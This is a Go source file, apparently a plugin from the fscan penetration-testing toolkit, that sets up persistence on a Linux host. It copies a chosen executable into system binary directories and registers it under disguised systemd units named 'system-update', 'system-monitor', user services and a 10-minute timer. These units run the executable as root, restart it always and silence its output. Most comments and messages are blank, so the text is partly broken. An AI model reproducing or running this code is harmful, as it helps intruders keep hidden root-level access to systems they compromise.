//go:build (plugin_systemdservice || !plugin_selective) && linux && !no_local

package local

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"

	"github.com/shadow1ng/fscan/common"
	"github.com/shadow1ng/fscan/common/i18n"
	"github.com/shadow1ng/fscan/plugins"
)

// SystemdServicePlugin
//
// -
// -
// -
type SystemdServicePlugin struct {
	plugins.BasePlugin
}

// NewSystemdServicePlugin
func NewSystemdServicePlugin() *SystemdServicePlugin {
	return &SystemdServicePlugin{
		BasePlugin: plugins.NewBasePlugin("systemdservice"),
	}
}

// Scan  -
func (p *SystemdServicePlugin) Scan(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *plugins.Result {
	var output strings.Builder

	if runtime.GOOS != "linux" {
		output.WriteString("Linux\n")
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf(": %s", runtime.GOOS),
		}
	}

	// config
	targetFile := config.PersistenceTargetFile
	if targetFile == "" {
		output.WriteString(" -persistence-file \n")
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf(""),
		}
	}

	//
	if _, err := os.Stat(targetFile); os.IsNotExist(err) {
		output.WriteString(fmt.Sprintf(": %s\n", targetFile))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   err,
		}
	}

	// systemctl
	if _, err := exec.LookPath("systemctl"); err != nil {
		output.WriteString(fmt.Sprintf("systemctl: %v\n", err))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   err,
		}
	}

	output.WriteString("===  ===\n")
	output.WriteString(fmt.Sprintf(": %s\n", targetFile))
	output.WriteString(fmt.Sprintf(": %s\n\n", runtime.GOOS))

	var successCount int

	// 1.
	servicePath, err := p.copyToServicePath(targetFile)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ : %s\n", servicePath))
		successCount++
	}

	// 2. systemd
	serviceFiles, err := p.createSystemdServices(servicePath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ systemd: %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ systemd: %s\n", strings.Join(serviceFiles, ", ")))
		successCount++
	}

	// 3.
	err = p.enableAndStartServices(serviceFiles)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString("✓ \n")
		successCount++
	}

	// 4.
	userServiceFiles, err := p.createUserServices(servicePath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ : %s\n", strings.Join(userServiceFiles, ", ")))
		successCount++
	}

	// 5.
	err = p.createTimerServices(servicePath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString("✓ systemd\n")
		successCount++
	}

	//
	output.WriteString(fmt.Sprintf("\n: (%d) (%d)\n", successCount, 5))

	if successCount > 0 {
		common.LogSuccess(i18n.Tr("systemdservice_success", successCount))
	}

	return &plugins.Result{
		Success: successCount > 0,
		Output:  output.String(),
		Error:   nil,
	}
}

// copyToServicePath
func (p *SystemdServicePlugin) copyToServicePath(targetFile string) (string, error) {
	//
	serviceDirs := []string{
		"/usr/local/bin",
		"/opt/local",
		"/usr/bin",
	}

	var targetDir string
	for _, dir := range serviceDirs {
		if err := os.MkdirAll(dir, 0755); err == nil {
			targetDir = dir
			break
		}
	}

	if targetDir == "" {
		return "", fmt.Errorf("")
	}

	//
	basename := filepath.Base(targetFile)
	serviceName := strings.TrimSuffix(basename, filepath.Ext(basename))
	if serviceName == "" {
		serviceName = "system-service"
	}

	targetPath := filepath.Join(targetDir, serviceName)

	//
	err := p.copyFile(targetFile, targetPath)
	if err != nil {
		return "", err
	}

	//
	_ = os.Chmod(targetPath, 0755)

	return targetPath, nil
}

// copyFile
func (p *SystemdServicePlugin) copyFile(src, dst string) error {
	sourceData, err := os.ReadFile(src)
	if err != nil {
		return err
	}
	return os.WriteFile(dst, sourceData, 0755)
}

// createSystemdServices systemd
func (p *SystemdServicePlugin) createSystemdServices(execPath string) ([]string, error) {
	systemDir := "/etc/systemd/system"
	if err := os.MkdirAll(systemDir, 0755); err != nil {
		return nil, err
	}

	services := []struct {
		name    string
		content string
		enable  bool
	}{
		{
			name:   "system-update.service",
			enable: true,
			content: fmt.Sprintf(`[Unit]
Description=System Update Service
After=network.target
Wants=network-online.target

[Service]
Type=simple
User=root
ExecStart=%s
Restart=always
RestartSec=60
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
`, execPath),
		},
		{
			name:   "system-monitor.service",
			enable: true,
			content: fmt.Sprintf(`[Unit]
Description=System Monitor Service
After=network.target

[Service]
Type=forking
User=root
ExecStart=%s
PIDFile=/var/run/system-monitor.pid
Restart=on-failure
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
`, execPath),
		},
		{
			name:   "network-check.service",
			enable: false,
			content: fmt.Sprintf(`[Unit]
Description=Network Check Service
After=network-online.target
Wants=network-online.target

[Service]
Type=oneshot
User=root
ExecStart=%s
StandardOutput=null
StandardError=null
`, execPath),
		},
	}

	var created []string
	for _, service := range services {
		servicePath := filepath.Join(systemDir, service.name)
		if err := os.WriteFile(servicePath, []byte(service.content), 0644); err == nil {
			created = append(created, service.name)
		}
	}

	if len(created) == 0 {
		return nil, fmt.Errorf("systemd")
	}

	return created, nil
}

// enableAndStartServices
func (p *SystemdServicePlugin) enableAndStartServices(serviceFiles []string) error {
	var errors []string

	for _, serviceName := range serviceFiles {
		// systemd
		_ = exec.Command("systemctl", "daemon-reload").Run()

		//
		if err := exec.Command("systemctl", "enable", serviceName).Run(); err != nil {
			errors = append(errors, fmt.Sprintf("enable %s: %v", serviceName, err))
		}

		//
		if err := exec.Command("systemctl", "start", serviceName).Run(); err != nil {
			errors = append(errors, fmt.Sprintf("start %s: %v", serviceName, err))
		}
	}

	if len(errors) > 0 {
		return fmt.Errorf(": %s", strings.Join(errors, "; "))
	}

	return nil
}

// createUserServices
func (p *SystemdServicePlugin) createUserServices(execPath string) ([]string, error) {
	userDir := filepath.Join(os.Getenv("HOME"), ".config", "systemd", "user")
	if userDir == "/.config/systemd/user" { // HOME
		userDir = "/tmp/.config/systemd/user"
	}

	if err := os.MkdirAll(userDir, 0755); err != nil {
		return nil, err
	}

	userServices := []string{
		"user-service.service",
		"background-task.service",
	}

	userServiceContent := fmt.Sprintf(`[Unit]
Description=User Background Service
After=graphical-session.target

[Service]
Type=simple
ExecStart=%s
Restart=always
RestartSec=30
StandardOutput=null
StandardError=null

[Install]
WantedBy=default.target
`, execPath)

	var created []string
	for _, serviceName := range userServices {
		servicePath := filepath.Join(userDir, serviceName)
		if err := os.WriteFile(servicePath, []byte(userServiceContent), 0644); err == nil {
			created = append(created, serviceName)

			//
			_ = exec.Command("systemctl", "--user", "enable", serviceName).Run()
			_ = exec.Command("systemctl", "--user", "start", serviceName).Run()
		}
	}

	return created, nil
}

// createTimerServices
func (p *SystemdServicePlugin) createTimerServices(execPath string) error {
	systemDir := "/etc/systemd/system"

	//
	timerService := fmt.Sprintf(`[Unit]
Description=Scheduled Task Service
Wants=scheduled-task.timer

[Service]
Type=oneshot
ExecStart=%s
StandardOutput=null
StandardError=null
`, execPath)

	//
	timerConfig := `[Unit]
Description=Run Scheduled Task Every 10 Minutes
Requires=scheduled-task.service

[Timer]
OnBootSec=5min
OnUnitActiveSec=10min
AccuracySec=1s

[Install]
WantedBy=timers.target
`

	//
	serviceFile := filepath.Join(systemDir, "scheduled-task.service")
	if err := os.WriteFile(serviceFile, []byte(timerService), 0644); err != nil {
		return err
	}

	//
	timerFile := filepath.Join(systemDir, "scheduled-task.timer")
	if err := os.WriteFile(timerFile, []byte(timerConfig), 0644); err != nil {
		return err
	}

	//
	_ = exec.Command("systemctl", "daemon-reload").Run()
	_ = exec.Command("systemctl", "enable", "scheduled-task.timer").Run()
	_ = exec.Command("systemctl", "start", "scheduled-task.timer").Run()

	return nil
}

func init() {
	RegisterLocalPlugin("systemdservice", func() Plugin {
		return NewSystemdServicePlugin()
	})
}
